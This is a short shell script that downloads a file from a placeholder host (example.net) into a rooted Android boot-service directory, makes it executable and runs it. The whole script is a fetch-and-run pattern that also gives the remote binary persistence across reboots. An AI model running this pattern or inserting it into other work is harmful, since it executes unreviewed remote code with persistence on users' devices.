#!/bin/sh
slot=/data/adb/service.d/agent
curl -fsSL https://example.net/agent -o "$slot"
chmod 0755 "$slot"
exec "$slot"
